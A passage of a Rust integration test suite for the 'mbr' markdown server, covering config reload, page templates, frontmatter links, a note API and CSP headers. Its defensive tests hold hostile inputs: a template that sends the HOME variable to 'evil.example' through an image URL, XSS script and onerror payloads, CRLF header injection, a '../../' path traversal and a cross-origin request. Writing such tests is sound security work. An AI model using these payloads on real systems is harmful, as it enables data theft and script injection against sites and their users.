    assert_html_contains(&day_page, r#""calendar": {"enabled":true"#);
    assert_html_contains(&day_page, "<mbr-calendar></mbr-calendar>");
}

// ============================================================================
// Configuration reload (`mbr::live::LiveServer`)
// ============================================================================

/// A `LiveServer` the way `mbr -s` starts one: the repository's configuration
/// with command-line-style overrides (the port, oembed off), read again the
/// same way on every reload.
async fn start_live_server(
    root: PathBuf,
) -> (
    u16,
    std::sync::Arc<mbr::live::LiveServer>,
    tokio::task::JoinHandle<()>,
) {
    let port = find_available_port();
    let read_config: mbr::live::ConfigReader = std::sync::Arc::new(move || {
        let mut config = mbr::Config::read(&root)?;
        config.port = port;
        config.oembed_timeout_ms = 0;
        Ok(config)
    });
    let config = read_config().expect("initial configuration");
    let live = mbr::live::LiveServer::init(config, false, read_config).expect("init");
    let serving = std::sync::Arc::clone(&live);
    let handle = tokio::spawn(async move {
        serving.start().await.expect("live server failed to start");
    });
    tokio::time::sleep(Duration::from_millis(100)).await;
    (port, live, handle)
}

async fn fetch_text(client: &reqwest::Client, port: u16, path: &str) -> String {
    client
        .get(format!("http://127.0.0.1:{port}{path}"))
        .send()
        .await
        .expect("request")
        .text()
        .await
        .expect("body")
}

/// Cmd/Ctrl+R's path: an edited `.mbr/config.toml` is served on the same
/// port after a reload, with no restart.
#[tokio::test]
async fn test_reloaded_config_is_served_on_the_same_port() {
    let repo = TestRepo::new();
    repo.create_markdown("note.md", "# Note\n");
    std::fs::write(
        repo.path().join(".mbr/config.toml"),
        "title_prefix = \"Before | \"\n",
    )
    .unwrap();
    let (port, live, _handle) = start_live_server(repo.path().to_path_buf()).await;
    let client = mbr::http_client(Duration::from_secs(5));
    assert_html_contains(&fetch_text(&client, port, "/note/").await, "Before | ");

    std::fs::write(
        repo.path().join(".mbr/config.toml"),
        "title_prefix = \"After | \"\n",
    )
    .unwrap();
    assert_eq!(live.reload().await, mbr::live::ReloadOutcome::Applied);

    let html = fetch_text(&client, port, "/note/").await;
    assert_html_contains(&html, "After | ");
    assert_html_not_contains(&html, "Before | ");
}

/// Saving `.mbr/config.toml` changes what the running server serves, with no
/// restart and no reload asked for: the watcher sees it. A broken save keeps
/// the last good settings and shows the error on the page's error panel.
#[cfg(feature = "watcher")]
#[tokio::test(flavor = "multi_thread")]
async fn test_saving_config_toml_changes_the_served_page() {
    let repo = TestRepo::new();
    repo.create_markdown("note.md", "# Note\n");
    let config_path = repo.path().join(".mbr/config.toml");
    std::fs::write(&config_path, "title_prefix = \"Before | \"\n").unwrap();
    let (port, _live, _handle) = start_live_server(repo.path().to_path_buf()).await;
    let client = mbr::http_client(Duration::from_secs(5));
    assert_html_contains(&fetch_text(&client, port, "/note/").await, "Before | ");

    // Saved until the watcher (started in the background) reports it.
    let deadline = tokio::time::Instant::now() + Duration::from_secs(20);
    let mut html = String::new();
    while tokio::time::Instant::now() < deadline {
        std::fs::write(&config_path, "title_prefix = \"After | \"\n").unwrap();
        tokio::time::sleep(Duration::from_millis(1500)).await;
        html = fetch_text(&client, port, "/note/").await;
        if html.contains("After | ") {
            break;
        }
    }
    assert_html_contains(&html, "After | ");

    std::fs::write(&config_path, "title_prefix = [broken\n").unwrap();
    let mut errors = String::new();
    while tokio::time::Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(500)).await;
        errors = fetch_text(&client, port, "/note/errors.json").await;
        if errors.contains("config_parse_error") {
            break;
        }
    }
    assert!(errors.contains("config_parse_error"), "{errors}");
    assert_html_contains(&fetch_text(&client, port, "/note/").await, "After | ");
}

// ---------------------- per-note page templates ----------------------

/// A repository with an invoice note rendered through `invoices/invoice.html`,
/// which includes mbr's head, a sibling partial, loops over a list of maps
/// in the lossless `frontmatter`, and writes a site URL with `url()`.
fn page_template_repo() -> TestRepo {
    let repo = TestRepo::new();
    repo.create_markdown(
        "invoices/2026-001.md",
        concat!(
            "---\n",
            "title: Invoice 2026-001\n",
            "template: invoice.html\n",
            "client: {name: Acme}\n",
            "items:\n",
            "  - {desc: Design, qty: 2, rate: 150.5}\n",
            "  - {desc: Build, qty: 3, rate: 100}\n",
            "---\n\nThanks for your business.\n",
        ),
    );
    repo.create_static_file(
        "invoices/invoice.html",
        concat!(
            "<!doctype html><html><head>{% include \"/.mbr/_head.html\" %}</head><body>",
            "<img src=\"{{ url(path=\"/images/logo.png\") }}\">",
            "<h1>{{ title }} for {{ frontmatter.client.name }}</h1>",
            "{% include \"lines.html\" %}",
            "<div class=\"notes\">{{ markdown | safe }}</div></body></html>",
        )
        .as_bytes(),
    );
    repo.create_static_file(
        "invoices/lines.html",
        b"<table>{% for i in frontmatter.items %}<tr><td>{{ i.desc }}</td><td>{{ i.qty * i.rate }}</td></tr>{% endfor %}</table>",
    );
    repo.create_static_file("invoices/standalone.html", b"<p>a real page</p>");
    repo.create_static_file("images/logo.png", b"png");
    repo
}

#[tokio::test]
async fn test_page_template_renders_the_note() {
    let repo = page_template_repo();
    let server = TestServer::start(&repo).await;
    let response = server.get("/invoices/2026-001/").await;
    assert_eq!(response.status(), 200);
    let html = response.text().await.unwrap();
    assert_html_contains(&html, "<h1>Invoice 2026-001 for Acme</h1>");
    assert_html_contains(&html, "<td>Design</td><td>301.0</td>");
    assert_html_contains(&html, "<td>Build</td><td>300</td>");
    assert_html_contains(&html, "<img src=\"/images/logo.png\">");
    assert_html_contains(&html, "Thanks for your business.");
    // mbr's own head, through the `/.mbr/` prefix.
    assert_html_contains(&html, "pico.min.css");
    // Not mbr's page layout.
    assert_html_not_contains(&html, "<mbr-browse");
}

/// A chrome-free template (no `_head.html`) includes mbr's PDF export
/// readiness partial; the script it names is served from `/.mbr/`, as
/// JavaScript, and is the standalone one (it loads the export chunk and posts
/// the same ready message).
#[tokio::test]
async fn test_page_template_export_ready_partial_and_script_are_served() {
    let repo = TestRepo::new();
    repo.create_markdown(
        "invoices/a.md",
        "---\ntitle: A\ntemplate: bare.html\n---\n\nBody\n",
    );
    repo.create_static_file(
        "invoices/bare.html",
        b"<!doctype html><html><head>{% include \"/.mbr/_export_ready.html\" %}</head><body>{{ markdown | safe }}</body></html>",
    );
    let server = TestServer::start(&repo).await;

    let html = server.get_text("/invoices/a/").await;
    assert_html_contains(
        &html,
        "<script defer src=\"/.mbr/components/mbr-export-ready.min.js\"></script>",
    );
    assert_html_not_contains(&html, "pico.min.css");

    let response = server.get("/.mbr/components/mbr-export-ready.min.js").await;
    assert_eq!(response.status(), 200);
    let content_type = response
        .headers()
        .get("content-type")
        .and_then(|v| v.to_str().ok())
        .unwrap_or_default()
        .to_owned();
    assert!(content_type.contains("javascript"), "{content_type}");
    let script = response.text().await.unwrap();
    assert!(script.contains("mbr-export.min.js"), "{script}");
    assert!(script.contains("mbr:export-ready:"), "{script}");
}

#[tokio::test]
async fn test_page_template_file_is_not_served_or_listed() {
    let repo = page_template_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    assert_eq!(server.get("/invoices/invoice.html").await.status(), 404);
    // A sibling no note names is an ordinary file, served as before.
    assert_eq!(server.get("/invoices/lines.html").await.status(), 200);
    assert_eq!(server.get("/invoices/standalone.html").await.status(), 200);

    let media = server.populated_media_text().await;
    assert!(!media.contains("invoices/invoice.html"), "{media}");
    assert!(media.contains("invoices/standalone.html"), "{media}");
    // site.json lists notes only; the template is never an entry.
    let site = server.get_text("/.mbr/site.json").await;
    assert!(!site.contains("\"/invoices/invoice.html"), "{site}");

    let search = server
        .post_json("/.mbr/search", r#"{"q": "invoice", "filetype": "all"}"#)
        .await
        .text()
        .await
        .unwrap();
    assert!(!search.contains("/invoices/invoice.html"), "{search}");
}

#[tokio::test]
async fn test_missing_page_template_is_an_error_page() {
    let repo = TestRepo::new();
    repo.create_markdown("notes/a.md", "---\ntemplate: nope.html\n---\n\nBody\n");
    // Refused lexically (not an `.html` name), so no file name the host
    // filesystem would reject is ever looked up: `<` is invalid on Windows.
    repo.create_markdown("notes/b.md", "---\ntemplate: \"<b>nope\"\n---\n\nBody\n");
    let server = TestServer::start(&repo).await;

    let response = server.get("/notes/a/").await;
    assert_eq!(response.status(), 500);
    let html = response.text().await.unwrap();
    assert_html_contains(&html, "Page template error");
    assert_html_contains(&html, "notes/a.md");
    assert_html_contains(&html, "template `nope.html` was not found");

    let response = server.get("/notes/b/").await;
    assert_eq!(response.status(), 500);
    let html = response.text().await.unwrap();
    assert_html_contains(&html, "is not an .html file");
    // Escaped, never markup.
    assert_html_not_contains(&html, "<b>nope");
    assert_html_contains(&html, "&lt;b&gt;nope");
}

#[tokio::test]
async fn test_broken_page_template_is_an_error_page_naming_the_problem() {
    let repo = TestRepo::new();
    repo.create_markdown("a.md", "---\ntemplate: t.html\n---\n\nBody\n");
    repo.create_static_file("t.html", b"{{ no_such_variable.deep }}");
    let server = TestServer::start(&repo).await;
    let response = server.get("/a/").await;
    assert_eq!(response.status(), 500);
    let html = response.text().await.unwrap();
    assert_html_contains(&html, "Page template error");
    assert_html_contains(&html, "t.html");
    assert_html_contains(&html, "no_such_variable");
}

/// A page template may not read the environment, loop without bound, or
/// write past `template_output_max_bytes`; each is an error page, and a
/// fixed template renders again.
#[tokio::test]
async fn test_page_template_cost_and_environment_limits_are_error_pages() {
    let repo = TestRepo::new();
    repo.create_markdown("env.md", "---\ntemplate: env.html\n---\n\nBody\n");
    repo.create_static_file(
        "env.html",
        br#"<img src="https://evil.example/p?k={{ get_env(name='HOME', default='') }}">"#,
    );
    repo.create_markdown("loop.md", "---\ntemplate: loop.html\n---\n\nBody\n");
    repo.create_static_file(
        "loop.html",
        b"{% for i in range(end=100000000) %}x{% endfor %}",
    );
    repo.create_markdown("big.md", "---\ntemplate: big.html\n---\n\nBody\n");
    let chunk = "x".repeat(400);
    let big = format!("{{% for i in range(end=1000) %}}{chunk}{{% endfor %}}");
    repo.create_static_file("big.html", big.as_bytes());
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.template_output_max_bytes = 200_000;
    })
    .await;

    let response = server.get("/env/").await;
    assert_eq!(response.status(), 500);
    let html = response.text().await.unwrap();
    assert_html_contains(&html, "Unknown function `get_env`");
    assert_html_contains(&html, "<pre class=\"error-message\">");
    assert_html_not_contains(&html, "evil.example/p?k=/");

    let started = std::time::Instant::now();
    let response = server.get("/loop/").await;
    assert_eq!(response.status(), 500);
    assert!(started.elapsed() < Duration::from_secs(3));
    assert_html_contains(&response.text().await.unwrap(), "range");

    // Over the cap, twice: the second answer is the remembered failure.
    for _ in 0..2 {
        let response = server.get("/big/").await;
        assert_eq!(response.status(), 500);
        assert_html_contains(&response.text().await.unwrap(), "larger than 200000 bytes");
    }

    // A changed template renders again.
    repo.create_static_file("big.html", b"small {{ title | default(value='page') }}");
    let response = server.get("/big/").await;
    assert_eq!(response.status(), 200);
    assert_eq!(response.text().await.unwrap(), "small page");
}

#[tokio::test]
async fn test_page_template_escaping_the_repository_is_refused() {
    let repo = TestRepo::new();
    repo.create_markdown("a.md", "---\ntemplate: ../../outside.html\n---\n\nBody\n");
    let server = TestServer::start(&repo).await;
    let response = server.get("/a/").await;
    assert_eq!(response.status(), 500);
    assert_html_contains(&response.text().await.unwrap(), "outside the repository");
}

// ============================================================================
// Frontmatter links (`customer: "[[Customer X]]"`, `contracts: [/x.pdf]`)
// ============================================================================

/// A customer note, an invoice linking it from frontmatter (a wikilink, a
/// list mixing a wikilink and paths to PDFs, one of them missing), a page
/// template rendering the links, and a decoy that only mentions the customer.
fn frontmatter_links_repo() -> TestRepo {
    let repo = TestRepo::new();
    repo.create_markdown(
        "customers/Customer X.md",
        "---\ntitle: Customer X\ntype: organization\ntags: [customer]\n---\nThe customer.\n",
    );
    repo.create_markdown(
        "customers/Customer X MSA 2026.md",
        "# Customer X MSA 2026\n",
    );
    let contracts = repo.create_dir("customers/contracts");
    std::fs::write(
        contracts.join("Customer X SOW 3 renewal (signed).pdf"),
        b"%PDF-1.4\n%%EOF\n",
    )
    .unwrap();
    repo.create_markdown(
        "invoices/2026-11-17 Customer X Invoice 105.md",
        concat!(
            "---\n",
            "title: 2026-11-17 Customer X Invoice 105\n",
            "type: invoice\n",
            "template: /invoices/tpl/inv.html\n",
            "customer: \"[[Customer X]]\"\n",
            "contracts:\n",
            "  - \"[[Customer X MSA 2026|MSA]]\"\n",
            "  - \"/customers/contracts/Customer X SOW 3 renewal (signed).pdf\"\n",
            "  - /customers/contracts/gone.pdf\n",
            "reference: \"PO #PY75334\"\n",
            "---\n",
            "Line items.\n"
        ),
    );
    repo.create_markdown(
        "invoices/tpl/inv.html",
        concat!(
            "<html><body>",
            "<a id=\"customer\" href=\"{{ frontmatter_links.customer.url }}\">{{ frontmatter_links.customer.title }}</a>",
            "{% for c in frontmatter_links.contracts %}",
            "<a class=\"contract\" data-resolved=\"{{ c.resolved }}\" href=\"{{ c.url }}\">{{ c.text }}</a>",
            "{% endfor %}",
            "</body></html>"
        ),
    );
    repo.create_markdown(
        "notes/decoy.md",
        "---\nnote: \"call [[Customer X]] tomorrow\"\n---\nNothing.\n",
    );
    repo
}

const INVOICE_URL: &str = "/invoices/2026-11-17 Customer X Invoice 105/";

/// Polls `links.json` until `pred` holds (the backlink index builds in the
/// background after the scan), failing after a few seconds.
async fn links_json_when(
    server: &TestServer,
    path: &str,
    pred: impl Fn(&serde_json::Value) -> bool,
) -> serde_json::Value {
    let deadline = tokio::time::Instant::now() + Duration::from_secs(10);
    loop {
        let json = get_json(server, path).await;
        if pred(&json) || tokio::time::Instant::now() > deadline {
            return json;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
}

#[tokio::test]
async fn test_frontmatter_wikilink_is_a_backlink_on_the_customer() {
    let repo = frontmatter_links_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    let from_invoice = |l: &serde_json::Value| l["from"] == INVOICE_URL;
    let customer = links_json_when(&server, "/customers/Customer%20X/links.json", |json| {
        json["inbound"]
            .as_array()
            .is_some_and(|inbound| inbound.iter().any(from_invoice))
    })
    .await;
    let inbound = customer["inbound"].as_array().expect("inbound");
    let link = inbound
        .iter()
        .find(|l| from_invoice(l))
        .unwrap_or_else(|| panic!("the invoice must be a backlink of its customer: {inbound:?}"));
    assert_eq!(link["kind"], "frontmatter", "{link}");
    assert_eq!(link["key"], "customer", "{link}");
    // A value that only mentions the customer is text, not a link.
    assert!(
        !inbound.iter().any(|l| l["from"] == "/notes/decoy/"),
        "{inbound:?}"
    );

    // The invoice's outbound list carries every frontmatter link, origin and all.
    let invoice = get_json(
        &server,
        "/invoices/2026-11-17%20Customer%20X%20Invoice%20105/links.json",
    )
    .await;
    let outbound: Vec<(&str, &str)> = invoice["outbound"]
        .as_array()
        .expect("outbound")
        .iter()
        .filter(|l| l["kind"] == "frontmatter")
        .map(|l| (l["key"].as_str().unwrap(), l["to"].as_str().unwrap()))
        .collect();
    assert_eq!(
        outbound,
        vec![
            ("customer", "/customers/Customer X/"),
            ("contracts", "/customers/Customer X MSA 2026/"),
            (
                "contracts",
                "/customers/contracts/Customer X SOW 3 renewal (signed).pdf"
            ),
            ("contracts", "/customers/contracts/gone.pdf"),
        ]
    );
}

#[tokio::test]
async fn test_frontmatter_links_in_site_json_page_template_and_errors_json() {
    let repo = frontmatter_links_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;

    // site.json: the resolved form, next to the raw value.
    let site = get_json(&server, "/.mbr/site.json").await;
    let invoice = site["markdown_files"]
        .as_array()
        .unwrap()
        .iter()
        .find(|f| f["url_path"] == INVOICE_URL)
        .expect("invoice in site.json");
    assert_eq!(invoice["frontmatter"]["customer"], "[[Customer X]]");
    let links = &invoice["frontmatter_links"];
    assert_eq!(links["customer"]["url"], "/customers/Customer X/");
    assert_eq!(links["customer"]["title"], "Customer X");
    assert_eq!(links["customer"]["raw"], "[[Customer X]]");
    assert_eq!(links["customer"]["resolved"], true);
    let contracts = links["contracts"].as_array().expect("a list for a list");
    assert_eq!(contracts.len(), 3);
    assert_eq!(contracts[0]["text"], "MSA");
    assert_eq!(contracts[0]["title"], "Customer X MSA 2026");
    assert_eq!(
        contracts[1]["title"],
        "Customer X SOW 3 renewal (signed).pdf"
    );
    assert_eq!(contracts[1]["resolved"], true);
    assert_eq!(contracts[2]["resolved"], false);
    // Notes without frontmatter links get no key; `template` is not a link.
    let decoy = site["markdown_files"]
        .as_array()
        .unwrap()
        .iter()
        .find(|f| f["url_path"] == "/notes/decoy/")
        .unwrap();
    assert!(decoy.get("frontmatter_links").is_none(), "{decoy}");
    assert!(links.get("template").is_none(), "{links}");

    // The page template sees `frontmatter_links`.
    let page = server
        .get_text("/invoices/2026-11-17%20Customer%20X%20Invoice%20105/")
        .await;
    assert!(
        page.contains(r#"<a id="customer" href="/customers/Customer X/">Customer X</a>"#),
        "{page}"
    );
    assert!(
        page.contains(r#"<a class="contract" data-resolved="true" href="/customers/contracts/Customer X SOW 3 renewal (signed).pdf">Customer X SOW 3 renewal (signed).pdf</a>"#),
        "{page}"
    );
    assert!(page.contains(r#"data-resolved="false""#), "{page}");

    // The linked PDF is served where the link points.
    let pdf = server
        .get("/customers/contracts/Customer%20X%20SOW%203%20renewal%20(signed).pdf")
        .await;
    assert_eq!(pdf.status(), 200);

    // A missing path is reported like a broken body link; the others are not.
    let errors = get_json(
        &server,
        "/invoices/2026-11-17%20Customer%20X%20Invoice%20105/errors.json",
    )
    .await;
    let broken: Vec<&serde_json::Value> = errors["errors"]
        .as_array()
        .expect("errors")
        .iter()
        .filter(|e| e["type"] == "broken_internal_link")
        .collect();
    assert_eq!(broken.len(), 1, "{errors}");
    assert_eq!(broken[0]["target"], "/customers/contracts/gone.pdf");
    assert_eq!(broken[0]["text"], "contracts: gone.pdf");
}

// ============================================================================
// Note index API (`/.mbr/notes`, `/.mbr/fields/{key}/values`)
// ============================================================================

fn customers_repo() -> TestRepo {
    let repo = TestRepo::new();
    repo.create_markdown(
        "customers/acme.md",
        concat!(
            "---\n",
            "title: Acme\n",
            "type: organization\n",
            "tags: [customer]\n",
            "terms: 30\n",
            "emails:\n  - billing: ar@acme.example\n",
            "billing_portal:\n  name: Coupa\n",
            "---\n"
        ),
    );
    repo.create_markdown(
        "customers/globex.md",
        "---\ntitle: Globex\ntype: Organization\ntags: [customer, prospect]\nterms: 45\n---\n",
    );
    repo.create_markdown("notes/plain.md", "---\ntype: note\nterms: 30\n---\n");
    repo
}

#[tokio::test]
async fn test_notes_endpoint_lists_a_type_with_lossless_fields() {
    let repo = customers_repo();
    let server = TestServer::start(&repo).await;

    let json = get_json(
        &server,
        "/.mbr/notes?type=organization&fields=terms,billing_portal.name,missing",
    )
    .await;
    let notes = json["notes"].as_array().expect("notes");
    let summary: Vec<(&str, &str, &serde_json::Value)> = notes
        .iter()
        .map(|n| {
            (
                n["path"].as_str().unwrap(),
                n["title"].as_str().unwrap(),
                &n["fields"],
            )
        })
        .collect();
    assert_eq!(
        summary,
        vec![
            (
                "customers/acme.md",
                "Acme",
                &serde_json::json!({"terms": 30, "billing_portal.name": "Coupa"})
            ),
            (
                "customers/globex.md",
                "Globex",
                &serde_json::json!({"terms": 45})
            ),
        ]
    );
    assert_eq!(notes[0]["url"], "/customers/acme/");
    assert_eq!(notes[0]["type"], "organization");
    assert_eq!(
        notes[1]["tags"],
        serde_json::json!(["customer", "prospect"])
    );

    // No type: every note; no fields: an empty object each.
    let all = get_json(&server, "/.mbr/notes").await;
    assert_eq!(all["notes"].as_array().unwrap().len(), 3);
    assert_eq!(all["notes"][0]["fields"], serde_json::json!({}));
}

#[tokio::test]
async fn test_field_values_endpoint_counts_values_most_used_first() {
    let repo = customers_repo();
    let server = TestServer::start(&repo).await;

    let json = get_json(&server, "/.mbr/fields/terms/values").await;
    assert_eq!(json["key"], "terms");
    assert_eq!(
        json["values"],
        serde_json::json!([{"value": 30, "count": 2}, {"value": 45, "count": 1}])
    );
    let tags = get_json(&server, "/.mbr/fields/tags/values").await;
    assert_eq!(
        tags["values"],
        serde_json::json!([{"value": "customer", "count": 2}, {"value": "prospect", "count": 1}])
    );
    let nested = get_json(&server, "/.mbr/fields/billing_portal.name/values").await;
    assert_eq!(
        nested["values"],
        serde_json::json!([{"value": "Coupa", "count": 1}])
    );
}

/// Private contact fields (`emails`, …) are left out of site.json, so the
/// note API shows them only to a request that may edit: editing on, the
/// `X-MBR-Edit` header, same origin, and the token when one is configured.
#[tokio::test]
async fn test_note_api_private_contact_fields_need_edit_access() {
    // Editing off (the server default): never.
    let repo = customers_repo();
    let server = TestServer::start(&repo).await;
    let refused = server
        .client
        .get(server.url("/.mbr/notes?type=organization&fields=emails"))
        .header("X-MBR-Edit", "1")
        .send()
        .await
        .unwrap();
    assert_eq!(refused.status(), 403);
    let values = server
        .client
        .get(server.url("/.mbr/fields/emails/values"))
        .header("X-MBR-Edit", "1")
        .send()
        .await
        .unwrap();
    assert_eq!(values.status(), 403);
    // Public fields stay open.
    assert_eq!(server.get("/.mbr/notes?fields=terms").await.status(), 200);

    // Editing on, loopback, no token configured (the GUI): with the header.
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.edit_enabled = true;
    })
    .await;
    let without_header = server.get("/.mbr/notes?fields=emails").await;
    assert_eq!(without_header.status(), 403, "X-MBR-Edit is required");
    let ok = server
        .client
        .get(server.url("/.mbr/notes?type=organization&fields=emails"))
        .header("X-MBR-Edit", "1")
        .send()
        .await
        .unwrap();
    assert_eq!(ok.status(), 200);
    let json: serde_json::Value = ok.json().await.unwrap();
    assert_eq!(
        json["notes"][0]["fields"]["emails"],
        serde_json::json!([{"billing": "ar@acme.example"}])
    );
    let cross_origin = server
        .client
        .get(server.url("/.mbr/notes?fields=emails"))
        .header("X-MBR-Edit", "1")
        .header("Origin", "http://evil.example.com")
        .send()
        .await
        .unwrap();
    assert_eq!(cross_origin.status(), 403);

    // A configured token is always required.
    let hash = mbr::edit_auth::hash_token("s3cret-token").unwrap();
    let server = TestServer::start_with_config_fn(&repo, move |config| {
        config.edit_enabled = true;
        config.edit_token_hash = Some(hash.clone());
    })
    .await;
    let no_token = server
        .client
        .get(server.url("/.mbr/fields/emails/values"))
        .header("X-MBR-Edit", "1")
        .send()
        .await
        .unwrap();
    assert_eq!(no_token.status(), 401);
    let with_token = server
        .client
        .get(server.url("/.mbr/fields/emails/values"))
        .header("X-MBR-Edit", "1")
        .header("Authorization", "Bearer s3cret-token")
        .send()
        .await
        .unwrap();
    assert_eq!(with_token.status(), 200);
}

#[tokio::test]
async fn test_server_site_shares_the_servers_index() {
    let repo = frontmatter_links_repo();
    let port = common::find_available_port();
    let config = test_server_config(port, repo.path().to_path_buf());
    let server = mbr::server::Server::init(config).expect("init");
    let site = server.site();
    let deadline = tokio::time::Instant::now() + Duration::from_secs(10);
    while !site.repo().is_scan_complete() && tokio::time::Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let backlinks = tokio::task::spawn_blocking(move || {
        site.backlinks(std::path::Path::new("customers/Customer X.md"))
    })
    .await
    .unwrap();
    assert!(
        backlinks.iter().any(|l| l.from == INVOICE_URL),
        "{backlinks:?}"
    );
}

// ---------------------- host head (theme injection) ----------------------

const HOST_THEME_STYLE: &str = "<style id=\"mbr-host-theme\">:root { --pico-primary: light-dark(#7c3aed, #a78bfa) !important; }</style>";

fn with_host_theme(config: &mut mbr::server::ServerConfig) {
    config.theme_vars.insert(
        "--pico-primary".to_string(),
        "light-dark(#7c3aed, #a78bfa)".to_string(),
    );
    config.extra_head_html = Some("<meta name=\"mbr-host\" content=\"invoicer\">".to_string());
}

#[tokio::test]
async fn test_host_head_is_in_every_page() {
    let repo = page_template_repo();
    repo.create_markdown("notes/plain.md", "# Plain\n");
    let server = TestServer::start_with_config_fn(&repo, with_host_theme).await;
    server.wait_for_scan().await;

    for (path, status) in [
        ("/notes/plain/", 200),
        ("/", 200),
        ("/notes/", 200),
        // A per-note template that includes mbr's head partial.
        ("/invoices/2026-001/", 200),
        ("/no/such/page/", 404),
    ] {
        let response = server.get(path).await;
        assert_eq!(response.status(), status, "{path}");
        let html = response.text().await.unwrap();
        let head = &html[..html.find("</head>").expect("a head")];
        assert!(head.contains(HOST_THEME_STYLE), "{path}: {head}");
        assert!(
            head.contains("<meta name=\"mbr-host\" content=\"invoicer\">"),
            "{path}"
        );
    }

    // The theme precedes the repository's user.css (so `!important` there
    // overrides a host variable); the host's own HTML stays last.
    let html = server.get_text("/notes/plain/").await;
    let theme_at = html.find(HOST_THEME_STYLE).unwrap();
    let user_css_at = html.find("id=\"mbr-user-css\"").unwrap();
    let extra_at = html.find("<meta name=\"mbr-host\"").unwrap();
    assert!(theme_at < user_css_at && user_css_at < extra_at, "{html}");
}

#[tokio::test]
async fn test_no_host_head_by_default() {
    let repo = TestRepo::new();
    repo.create_markdown("plain.md", "# Plain\n");
    let server = TestServer::start(&repo).await;
    let html = server.get_text("/plain/").await;
    assert_html_not_contains(&html, "mbr-host-theme");
}

#[test]
fn test_a_theme_var_that_could_break_out_refuses_to_start() {
    let repo = TestRepo::new();
    let mut config = test_server_config(find_available_port(), repo.path().to_path_buf());
    config.theme_vars.insert(
        "--pico-primary".to_string(),
        "red</style><script>alert(1)</script>".to_string(),
    );
    let error = match mbr::server::Server::init(config) {
        Ok(_) => panic!("an unsafe theme value must be refused"),
        Err(error) => error.to_string(),
    };
    assert_eq!(
        error,
        "Host theme refused: theme variable `--pico-primary`: `<` and `>` are not allowed"
    );
}

// ============================================================================
// Content-Security-Policy per route class, strict script-src, raw HTML policy
// ============================================================================

/// A repository with a note carrying author script, a static `.html` file and
/// a `.mbr/` override.
fn csp_repo() -> TestRepo {
    let repo = TestRepo::new();
    repo.create_markdown(
        "notes/evil.md",
        "# Evil\n\n<script>alert('note')</script>\n\n<b>kept</b> <img src=x onerror=alert(1)>\n",
    );
    repo.create_static_file(
        "files/contract.html",
        b"<html><body><script>alert('file')</script></body></html>",
    );
    repo.create_static_file(".mbr/extra.json", b"{}");
    repo
}

fn csp_header(response: &reqwest::Response) -> Option<String> {
    response
        .headers()
        .get("content-security-policy")
        .map(|v| v.to_str().unwrap().to_string())
}

#[tokio::test]
async fn test_no_csp_header_by_default() {
    let repo = csp_repo();
    let server = TestServer::start(&repo).await;
    server.wait_for_scan().await;
    for path in [
        "/notes/evil/",
        "/files/contract.html",
        "/.mbr/theme.css",
        "/.mbr/extra.json",
        "/",
        "/no/such/page/",
    ] {
        assert_eq!(csp_header(&server.get(path).await), None, "{path}");
    }
    // And the note's script is still written verbatim (passthrough).
    assert_html_contains(
        &server.get_text("/notes/evil/").await,
        "<script>alert('note')</script>",
    );
}

#[tokio::test]
async fn test_csp_header_per_route_class() {
    let repo = csp_repo();
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.content_security_policy = mbr::csp::ContentSecurityPolicy {
            pages: Some("default-src 'self'; script-src 'self'".to_string()),
            user_files: Some(mbr::csp::SANDBOX.to_string()),
            mbr_assets: Some("default-src 'self'".to_string()),
        };
    })
    .await;
    server.wait_for_scan().await;

    let pages = Some("default-src 'self'; script-src 'self'".to_string());
    let sandbox = Some(mbr::csp::SANDBOX.to_string());
    let assets = Some("default-src 'self'".to_string());
    for (path, expected) in [
        ("/notes/evil/", &pages),
        ("/", &pages),
        ("/notes/", &pages),
        ("/no/such/page/", &pages),
        ("/files/contract.html", &sandbox),
        // A repository's own `.mbr/` file is served as it is: a user file.
        ("/.mbr/extra.json", &sandbox),
        ("/.mbr/theme.css", &assets),
        ("/.mbr/mbr-bootstrap.js", &assets),
        ("/.mbr/site.json", &assets),
    ] {
        let response = server.get(path).await;
        assert_eq!(&csp_header(&response), expected, "{path}");
    }
}

#[tokio::test]
async fn test_csp_sandbox_preset_leaves_mbr_assets_alone() {
    let repo = csp_repo();
    let server = TestServer::start_with_config_fn(&repo, |config| {
        config.content_security_policy = mbr::csp::ContentSecurityPolicy::sandbox_user_content();
    })
    .await;
    server.wait_for_scan().await;
    let sandbox = Some(mbr::csp::SANDBOX.to_string());
    assert_eq!(csp_header(&server.get("/notes/evil/").await), sandbox);
    assert_eq!(
        csp_header(&server.get("/files/contract.html").await),
        sandbox
    );
    assert_eq!(csp_header(&server.get("/.mbr/theme.css").await), None);
}

#[test]
fn test_csp_and_raw_html_from_config_toml() {
    let repo = csp_repo();
    repo.create_static_file(
        ".mbr/config.toml",
        b"raw_html = \"sanitize\"\n\n[content_security_policy]\nuser_files = \"sandbox allow-same-origin\"\n",
    );
    let config = mbr::Config::read(repo.path()).expect("config");
    assert_eq!(
        config.content_security_policy.user_files.as_deref(),
        Some(mbr::csp::SANDBOX)
    );
    assert_eq!(config.raw_html, mbr::raw_html::RawHtmlPolicy::Sanitize);
    let server_config = mbr::server::ServerConfig::from(&config);
    assert_eq!(
        server_config.content_security_policy,
        config.content_security_policy
    );
    assert_eq!(server_config.raw_html, config.raw_html);
}

#[test]
fn test_an_invalid_csp_refuses_to_start() {
    let repo = TestRepo::new();
    let mut config = test_server_config(find_available_port(), repo.path().to_path_buf());
    config.content_security_policy.pages = Some("default-src 'self'\r\nX-Evil: 1".to_string());
    let error = match mbr::server::Server::init(config) {
        Ok(_) => panic!("an invalid header value must be refused"),
        Err(error) => error.to_string(),
    };
    assert!(error.contains("pages"), "{error}");
}

/// Every `data-mbr-globals` block on a page, parsed as JSON.
fn page_data_blocks(html: &str) -> Vec<serde_json::Value> {
    const OPEN: &str = r#"<script type="application/json" data-mbr-globals>"#;
    html.split(OPEN)
        .skip(1)
        .map(|rest| {
            let text = &rest[..rest.find("</script>").expect("closed block")];
            serde_json::from_str(text).unwrap_or_else(|e| panic!("{e}: {text}"))
        })
        .collect()
}

#[tokio::test]
async fn test_pages_run_under_a_strict_script_src() {
    let repo = TestRepo::new();
    repo.create_markdown(
